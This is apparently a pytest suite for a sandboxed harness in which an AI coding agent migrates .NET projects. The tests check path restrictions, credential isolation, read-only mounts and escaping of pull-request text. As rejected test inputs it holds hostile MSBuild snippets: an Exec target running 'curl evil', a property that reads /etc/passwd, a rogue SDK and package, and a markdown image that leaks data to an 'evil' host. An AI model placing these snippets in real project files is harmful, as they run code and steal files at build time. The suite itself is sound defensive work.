"""外层程序的自测：不需要 docker，不花钱。python -m pytest test_migrator.py -q"""
import json
import os
import subprocess

import pytest

import migrator as m

BATCH = m.load_batch(1)
CSPROJ = ('<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>'
          '<ProjectReference Include="..\\InstantDelivery.Common\\InstantDelivery.Common.csproj" /></ItemGroup></Project>')
P = "src/InstantDelivery.Model/InstantDelivery.Model.csproj"


def refused(changes):
    with pytest.raises(m.Refused) as e:
        m.check_changes(changes, BATCH)
    return e.value.status, str(e.value)


def test_good_changes_pass():
    m.check_changes({"src/InstantDelivery.Model/Packages/PackageDto.cs": "x\n", P: CSPROJ, "src/old.cs": None}, BATCH)


@pytest.mark.parametrize("path", ["baseline/golden-contract/x.cs", "migrator/verify.sh", "src/../baseline/x.cs",
                                  "/src/x.cs", "src/a b.cs", "src/x.sh", "src/Directory.Build.targets"])
def test_bad_paths(path):
    assert refused({path: "x"})[0] == "rejected"


def test_empty_and_too_big():
    assert refused({})[0] == "no_change"
    assert "上限" in refused({f"src/{i}.cs": "" for i in range(61)})[1]
    assert "上限" in refused({"src/a.cs": "\n" * 3000})[1]


@pytest.mark.parametrize("inner", [
    '<Target Name="x"><Exec Command="curl evil" /></Target>', '<Import Project="x.props" />',
    '<PropertyGroup><PostBuildEvent>id</PostBuildEvent></PropertyGroup>', '<Sdk Name="Evil.Sdk" Version="1" />',
    "<ItemGroup><Compile Include='../../InstantDelivery.Model/X.cs' /></ItemGroup>",
    "<ItemGroup><ProjectReference Include='..\\..\\InstantDelivery.Model\\InstantDelivery.Model.csproj' /></ItemGroup>",
    '<ItemGroup><ProjectReference Include="C:\\x.csproj" /></ItemGroup>',
    '<ItemGroup><PackageReference Include="Evil" Version="1.0.0" /></ItemGroup>',
    '<ItemGroup><PackageReference Include="Newtonsoft.Json" Version="*" /></ItemGroup>',
    '<PropertyGroup><AssemblyName>$([System.IO.File]::ReadAllText("/etc/passwd"))</AssemblyName></PropertyGroup>',
    '<PropertyGroup Condition="true"></PropertyGroup>', '<broken'])
def test_project_files_cannot_run_or_reach_out(inner):
    assert refused({P: CSPROJ.replace("</Project>", inner + "</Project>")})[0] == "rejected"


def test_project_sdk_is_fixed():
    assert refused({P: CSPROJ.replace("Microsoft.NET.Sdk", "Evil.Sdk/1.0")})[0] == "rejected"


def test_reference_solution_files_pass():
    script = (m.HERE / "box" / "copy_batch01.sh").read_text(encoding="utf-8")
    parts = script.split("<<'X'\n")[1:]
    files = dict(zip(["src/a/a.csproj", "src/b/b.csproj", "src/x.slnx"], (p.split("\nX\n")[0] for p in parts)))
    for path, text in files.items():
        assert m.project_problems(path, text, BATCH) == []


@pytest.mark.parametrize("raw", ["{bad", "[]", '{"result": 5}', '{"tool_calls": 1}', '{"result": {"total_cost_usd": "x"}}'])
def test_broken_box_record_is_an_agent_error(tmp_path, raw):
    (tmp_path / "r.json").write_text(raw)
    with pytest.raises(m.Refused) as e:
        m.read_box(tmp_path / "r.json")
    assert e.value.status == "agent_error"


def test_box_record_without_an_answer(tmp_path):
    (tmp_path / "r.json").write_text('{"result": {"final": null}}')
    assert m.read_box(tmp_path / "r.json")[1]["final"] == ""


def test_verify_cannot_write_the_standard(tmp_path):
    text = " ".join(m.verify_args("v", tmp_path))
    assert "target=/work/baseline,readonly" in text and "target=/work/migrator,readonly" in text


def test_package_reference_is_fine():
    m.check_changes({P: CSPROJ.replace("</ItemGroup>", '<PackageReference Include="Newtonsoft.Json" Version="13.0.4" /></ItemGroup>')}, BATCH)


def test_collect():
    before = {"src/a.cs": b"1", "src/b.cs": b"1", "old/c.cs": b"1"}
    changes, bad = m.collect(before, {"src/a.cs": b"2", "old/c.cs": b"2", "src/d.cs": b"\xff", "src/e": None}, "src/")
    assert changes == {"src/a.cs": "2", "src/b.cs": None}
    assert len(bad) == 3


@pytest.mark.skipif(os.name == "nt", reason="Windows 上建符号链接要管理员权限")
def test_snapshot_never_follows_links(tmp_path):
    (tmp_path / "secret").write_text("s")
    w = tmp_path / "w"
    w.mkdir()
    (w / "link").symlink_to(tmp_path / "secret")
    (w / "dir").symlink_to(tmp_path)
    (w / "obj").mkdir()
    (w / "obj" / "x").write_text("x")
    assert m.snapshot(w) == {"link": None, "dir": None}


def test_boxes_have_no_credentials(monkeypatch, tmp_path):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-REALKEY-0123456789abcdef")
    monkeypatch.setenv("GH_TOKEN", "ghp_0123456789abcdef0123456789")
    agent, check = " ".join(m.agent_args("a", tmp_path, tmp_path)), " ".join(m.verify_args("v", tmp_path))
    for text in (agent, check):
        assert "REALKEY" not in text and "ghp_" not in text and "docker.sock" not in text
        assert "--cap-drop ALL" in text and "--read-only" in text and f"--network {m.NET} " in text
    assert m.DUMMY_KEY in agent and "ANTHROPIC" not in check


def test_verify_gets_no_api(monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(m, "load_key", lambda: pytest.fail("验收不该读真 key"))
    monkeypatch.setattr(m, "docker", lambda *a, **k: seen.append((a, k)) or subprocess.CompletedProcess(a, 0, "listening", ""))
    m.proxy_up(tmp_path / "logs", m.MODEL, 0)
    args, kw = next(x for x in seen if x[0][0] == "run")
    assert args[args.index("--max-requests") + 1] == "0"
    assert kw["env"]["ANTHROPIC_API_KEY"] == m.DUMMY_KEY


def test_answer_cannot_break_out_of_the_pr_body():
    rec = {"title": "批 1", "model": "x", "cost": 0.01, "seconds": 5, "verify": {"ok": True}, "base_sha": "a" * 40,
           "run": "r", "answer": "```\n![x](https://evil/?d=1)\nCloses #1 @someone"}
    body = m.pr_text(rec)[1]
    assert "````text" in body and body.rstrip().endswith("````")


def test_publish_refuses(monkeypatch, tmp_path):
    monkeypatch.setattr(m, "RUNS", tmp_path)
    monkeypatch.setattr(m, "git", lambda *a, **k: pytest.fail("不该走到 git"))
    ok = {"fake": None, "status": "ok", "batch": 1, "changes_sha256": "0" * 64}
    for i, rec in enumerate([{**ok, "fake": "copy"}, {**ok, "status": "verify_failed"}, ok]):
        d = tmp_path / str(i)
        d.mkdir()
        (d / "record.json").write_text(json.dumps(rec))
        (d / "changes.json").write_text("{}")
        with pytest.raises(SystemExit) as e:
            m.main(["publish", str(i)])
        assert "不发布" in str(e.value)


@pytest.mark.parametrize("url", ["https://github.com/me/repo.git", "https://github.com/me/repo", "git@github.com:me/repo.git"])
def test_pr_goes_to_origin(monkeypatch, url):
    monkeypatch.setattr(m, "git", lambda *a, **k: url if a == ("config", "--get", "remote.origin.url") else pytest.fail(str(a)))
    assert m.origin_slug() == "me/repo"
